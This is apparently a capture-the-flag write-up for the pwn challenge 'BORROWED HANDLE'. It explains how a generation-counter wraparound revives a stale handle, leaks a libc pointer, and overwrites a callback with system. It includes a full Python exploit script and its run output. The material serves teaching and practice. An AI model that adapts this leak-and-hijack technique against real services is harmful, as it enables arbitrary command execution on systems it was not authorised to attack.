# BORROWED HANDLE

**Event:** 0xV01D CTF: The Final Exploit 2026
**Category:** pwn
**Flag:** `0xV01D{zero_chime_floats_bold_plank_shines_summit}`

---

A native service keeps strings and parcels in an 8-slot object table and hands
out references. A handle is `((slot + 1) << 16) | generation`, and every acquire
reply shows the raw handle. Objects can be closed, but their references stay in
the table forever. `src/` has the service (`service.c`, `art_sim.c`) and the
stdio harness the instance runs (`harness_stdio.c`); `libc.so.6` is the exact
libc the service is linked against.

![BORROWED HANDLE, handout](../images/writeups/0xv01d-final-exploit-2026-borrowed-handle-1.webp "1600x948")

Two design decisions do the work. `release()` advances the slot generation by
the released object's own length plus one:

```c
uint32_t incr = obj_len(type, g_slots[s].ptr) + 1;
g_slots[s].gen = (uint16_t)((g_slots[s].gen + incr) & GEN_MASK);
```

and `READ` on a reference whose slot has been recycled to a new object (the
serial differs) dumps the first 16 bytes of whatever occupies the slot now.

The free slots are split into two FIFO queues: strings draw from the even slots
(0, 2, 4, 6) and parcels from the odd slots (1, 3, 5, 7). A stale string
reference can never resolve to a parcel, so the stale reference has to be a
parcel reference.

## First attempt

The chain itself worked on the first live run, but the client hung at the end.
It waited for a reply line that was exactly `OK`:

```python
line = f.readline().decode("latin1").rstrip("\r\n")
if line == "OK":
    break
```

The flag file has no trailing newline, so the harness writes `<flag>OK` on one
line and that check never fires. The socket times out:

![BORROWED HANDLE, stuck](../images/writeups/0xv01d-final-exploit-2026-borrowed-handle-2.webp "1600x948")

The fix is to strip a trailing `OK` from the line instead of matching the whole
line.

## The chain

1. **Park the other parcel slots.** Parcels come from slots 1, 3, 5, 7 in FIFO
   order. Creating three parcels after the first one leaves slots 3, 5 and 7
   live, so every later `PARCEL` reuses slot 1.
2. **Wrap slot 1's generation.** A parcel with a 1023-byte payload advances the
   generation by 1024 when released. 64 releases give `64 * 1024 = 65536`, which
   is 0 modulo 2^16, so slot 1's generation comes back to 0 and the first parcel
   reference (handle `0x20000`, gen 0) resolves again.
3. **Leak the header.** The slot now holds a fresh parcel with a different
   serial, so `READ` on the stale reference takes the stale-alias branch and
   dumps the new parcel header: `cb` (a `puts` pointer) and the magic
   `0x4445574f52524f42` ("BORROWED").
4. **Overwrite the callback.** `EDIT` on the stale reference writes 16 bytes at
   the parcel header: `cb = system`, magic preserved.
5. **Flush.** `FLUSH` on the live parcel reference checks the magic and calls
   `cb(cmd)`, where `cmd` is the harness's `cat <flag path>`.

## solve.py

```python
#!/usr/bin/env python3
"""BORROWED HANDLE (0xV01D CTF 2026, pwn).

The service keeps 8 object slots. A handle is ((slot + 1) << 16) | gen and
release() advances the slot generation by the released object's length + 1.
Parcels live in the odd slots (1, 3, 5, 7) and are handed out FIFO.

  * Hold slots 3, 5, 7 live so every later PARCEL reuses slot 1.
  * A parcel with a 1023-byte payload advances slot 1's generation by 1024.
    64 releases give 65536 == 0 mod 2^16, so slot 1's generation wraps back
    to 0 and the first parcel reference (handle 0x20000) resolves again.
  * The slot now holds a different parcel (new serial), so READ on that
    stale reference dumps the first 16 bytes of the new parcel header:
    cb = puts and magic = "BORROWED".
  * EDIT on the stale reference writes 16 bytes at the parcel header:
    cb = system, magic kept intact.
  * FLUSH on the live parcel reference calls cb(cmd) = system("cat <flag>").
"""
import re
import socket
import sys

MAGIC = 0x4445574F52524F42          # "BORROWED" little-endian
PUTS_OFF = 0x87A00                  # shipped libc.so.6 (glibc 2.39)
SYSTEM_OFF = 0x58780

HOST = "borrowed.txtt.xyz"
PORT = 11383
PAYLOAD_LEN = 1023                  # len + 1 = 1024 per release
RELEASES = 65536 // (PAYLOAD_LEN + 1)

def main():
    host = sys.argv[1] if len(sys.argv) > 1 else HOST
    port = int(sys.argv[2]) if len(sys.argv) > 2 else PORT

    s = socket.create_connection((host, port), timeout=30)
    s.settimeout(30)
    f = s.makefile("rb")

    def cmd(line):
        s.sendall(line.encode() + b"\n")
        return f.readline().decode("latin1").rstrip("\r\n")

    while True:                                  # banner up to READY
        line = f.readline().decode("latin1").rstrip("\r\n")
        if line == "READY":
            break

    payload = "41" * PAYLOAD_LEN

    # r0: first parcel -> slot 1, gen 0. Keep it as the stale reference.
    rep = cmd("PARCEL " + payload)
    ref0 = int(re.match(r"OK r=(\d+) h=0x20000", rep).group(1))
    assert cmd("REL %d" % ref0) == "OK"          # release #1 of slot 1

    # park slots 3, 5, 7 so the parcel queue only ever hands back slot 1
    for _ in range(3):
        assert cmd("PARCEL " + payload).startswith("OK r=")

    # remaining releases; the generation comes back to 0 mod 2^16
    for _ in range(RELEASES - 1):
        rep = cmd("PARCEL " + payload)
        r = int(re.match(r"OK r=(\d+) h=0x2[0-9a-f]{4}", rep).group(1))
        assert cmd("REL %d" % r) == "OK"

    # occupy slot 1 with a fresh parcel: gen 0 again, new serial
    rep = cmd("PARCEL " + payload)
    assert rep.endswith("h=0x20000"), rep
    live = int(re.match(r"OK r=(\d+)", rep).group(1))

    # stale READ: first 16 bytes of the new parcel header
    leak = cmd("READ %d" % ref0)
    raw = bytes.fromhex(leak.split()[1])
    cb = int.from_bytes(raw[:8], "little")
    magic = int.from_bytes(raw[8:], "little")
    assert magic == MAGIC, hex(magic)
    libc = cb - PUTS_OFF
    system = libc + SYSTEM_OFF
    print("puts leak  = %#x" % cb)
    print("libc base  = %#x" % libc)
    print("system     = %#x" % system)

    # overwrite cb, keep magic
    edit = cmd("EDIT %d 16 %s" % (
        ref0,
        (system.to_bytes(8, "little") + MAGIC.to_bytes(8, "little")).hex(),
    ))
    assert edit == "OK", edit

    # FLUSH on the live parcel ref -> system("cat <flag>")
    s.sendall(("FLUSH %d" % live).encode() + b"\n")
    out = []
    while True:
        line = f.readline().decode("latin1").rstrip("\r\n")
        if not line:
            break
        if line.endswith("OK"):                  # flag file has no newline
            line = line[:-2]
            if line:
                out.append(line)
            break
        out.append(line)
    print("\n".join(out))

if __name__ == "__main__":
    main()
```

Run it against the instance:

```
$ python3 solve.py
puts leak  = 0x7660b9ebfa00
libc base  = 0x7660b9e38000
system     = 0x7660b9e90780
0xV01D{half_mantle_fades_mossy_gulf_saves_mews}
```

![BORROWED HANDLE, solve](../images/writeups/0xv01d-final-exploit-2026-borrowed-handle-3.webp "1600x948")

The instance regenerates the recovered key on every start. The key I submitted
and the platform accepted came from the first instance:
`0xV01D{zero_chime_floats_bold_plank_shines_summit}` (in `flag.txt`). The run
above is a re-run on a fresh instance, which returned a new key; the chain is
the same.

![BORROWED HANDLE, flag](../images/writeups/0xv01d-final-exploit-2026-borrowed-handle-4.webp "1600x948")
